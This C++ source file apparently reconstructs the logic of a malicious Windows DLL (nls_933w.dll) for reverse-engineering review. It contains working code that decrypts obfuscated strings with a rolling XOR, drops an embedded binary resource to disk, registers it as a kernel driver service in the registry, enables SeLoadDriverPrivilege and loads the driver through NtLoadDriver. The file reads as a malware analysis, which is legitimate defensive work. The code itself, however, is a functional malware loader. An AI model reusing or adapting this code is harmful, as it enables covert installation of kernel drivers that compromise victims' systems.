// Reconstructed C++ overview of nls_933w.dll + embedded driver logic (for review)
#include <cstdint>
#include <cstring>
#include <windows.h>

typedef LONG NTSTATUS;
typedef struct _UNICODE_STRING {
    USHORT Length;
    USHORT MaximumLength;
    PWSTR  Buffer;
} UNICODE_STRING, *PUNICODE_STRING;

typedef NTSTATUS (NTAPI *pfn_NtLoadDriver)(PUNICODE_STRING DriverServiceName);
typedef NTSTATUS (NTAPI *pfn_NtUnloadDriver)(PUNICODE_STRING DriverServiceName);
typedef BOOL (WINAPI *pfn_IsWow64Process)(HANDLE hProcess, PBOOL Wow64Process);

// Reversible rolling XOR routine (fcn.10005850)
inline uint8_t decrypt_byte(uint8_t cipher_byte, size_t idx_1based, uint8_t &key) {
    uint8_t plain = static_cast<uint8_t>(
        cipher_byte ^ static_cast<uint8_t>(idx_1based & 0xFFu) ^ key ^ 0x47u
    );
    key = static_cast<uint8_t>((key + cipher_byte) & 0xFFu);
    return plain;
}

void decode_blob(const uint8_t *blob, char *out, size_t out_cap) {
    if (!blob || !out || out_cap == 0) return;
    uint16_t len = static_cast<uint16_t>(blob[1] | (static_cast<uint16_t>(blob[2]) << 8));
    uint8_t key = blob[3];
    size_t n = (len < out_cap - 1) ? len : (out_cap - 1);
    for (size_t i = 1; i <= n; ++i) {
        out[i - 1] = static_cast<char>(decrypt_byte(blob[3 + i], i, key));
    }
    out[n] = '\0';
}

// 16-bit two's complement checksum (fcn.100019d0)
uint32_t pkt_checksum(const uint8_t *buf, size_t len) {
    uint32_t sum = 0;
    for (size_t i = 0; i + 1 < len; i += 2) {
        uint16_t w = static_cast<uint16_t>(buf[i] | (static_cast<uint16_t>(buf[i + 1]) << 8));
        sum += w;
    }
    if (len & 1u) {
        sum += buf[len - 1];
    }
    return (~sum) + 1u;
}

// Extract embedded binary/driver resource (fcn.1000104b)
int extract_binary_resource(HMODULE hMod, LPCSTR res_name, LPCSTR out_path) {
    HRSRC hRes = FindResourceA(hMod, res_name, "BINARY");
    if (!hRes) return 5;
    DWORD sz = SizeofResource(hMod, hRes);
    HGLOBAL hMem = LoadResource(hMod, hRes);
    void *ptr = hMem ? LockResource(hMem) : nullptr;
    if (!ptr || sz == 0) return 5;

    HANDLE hFile = CreateFileA(out_path, GENERIC_WRITE, 0, nullptr, CREATE_ALWAYS, 0, nullptr);
    if (hFile == INVALID_HANDLE_VALUE) return 5;

    DWORD written = 0;
    WriteFile(hFile, ptr, sz, &written, nullptr);
    CloseHandle(hFile);

    if (written != sz) {
        DeleteFileA(out_path);
        return 5;
    }
    return 0;
}

// Service registration under SYSTEM\CurrentControlSet\Services\WIN32M
bool register_driver_service(const char *service_name, const char *display_name, const char *image_path) {
    char subkey[256];
    std::snprintf(subkey, sizeof(subkey), "SYSTEM\\CurrentControlSet\\Services\\%s", service_name);

    HKEY hKey = nullptr;
    if (RegCreateKeyExA(HKEY_LOCAL_MACHINE, subkey, 0, nullptr, 0, KEY_WRITE, nullptr, &hKey, nullptr) != ERROR_SUCCESS) {
        return false;
    }

    DWORD dwType = 1;         // SERVICE_KERNEL_DRIVER
    DWORD dwStart = 3;        // SERVICE_DEMAND_START
    DWORD dwErrorControl = 1; // SERVICE_ERROR_NORMAL

    RegSetValueExA(hKey, "Type", 0, REG_DWORD, reinterpret_cast<const BYTE *>(&dwType), sizeof(dwType));
    RegSetValueExA(hKey, "Start", 0, REG_DWORD, reinterpret_cast<const BYTE *>(&dwStart), sizeof(dwStart));
    RegSetValueExA(hKey, "ErrorControl", 0, REG_DWORD, reinterpret_cast<const BYTE *>(&dwErrorControl), sizeof(dwErrorControl));
    RegSetValueExA(hKey, "DisplayName", 0, REG_SZ, reinterpret_cast<const BYTE *>(display_name), static_cast<DWORD>(std::strlen(display_name) + 1));
    RegSetValueExA(hKey, "ImagePath", 0, REG_SZ, reinterpret_cast<const BYTE *>(image_path), static_cast<DWORD>(std::strlen(image_path) + 1));

    RegCloseKey(hKey);
    return true;
}

// Enable SeLoadDriverPrivilege and invoke NtLoadDriver / NtUnloadDriver via NtDll.dll
NTSTATUS control_driver(bool load, PUNICODE_STRING service_registry_path) {
    HANDLE hToken = nullptr;
    if (OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &hToken)) {
        TOKEN_PRIVILEGES tp{};
        if (LookupPrivilegeValueA(nullptr, "SeLoadDriverPrivilege", &tp.Privileges[0].Luid)) {
            tp.PrivilegeCount = 1;
            tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
            AdjustTokenPrivileges(hToken, FALSE, &tp, sizeof(tp), nullptr, nullptr);
        }
        CloseHandle(hToken);
    }

    HMODULE hNtDll = GetModuleHandleA("NtDll.dll");
    if (!hNtDll) hNtDll = LoadLibraryA("NtDll.dll");
    if (!hNtDll) return -1;

    if (load) {
        auto fnLoad = reinterpret_cast<pfn_NtLoadDriver>(GetProcAddress(hNtDll, "NtLoadDriver"));
        return fnLoad ? fnLoad(service_registry_path) : -1;
    } else {
        auto fnUnload = reinterpret_cast<pfn_NtUnloadDriver>(GetProcAddress(hNtDll, "NtUnloadDriver"));
        return fnUnload ? fnUnload(service_registry_path) : -1;
    }
}
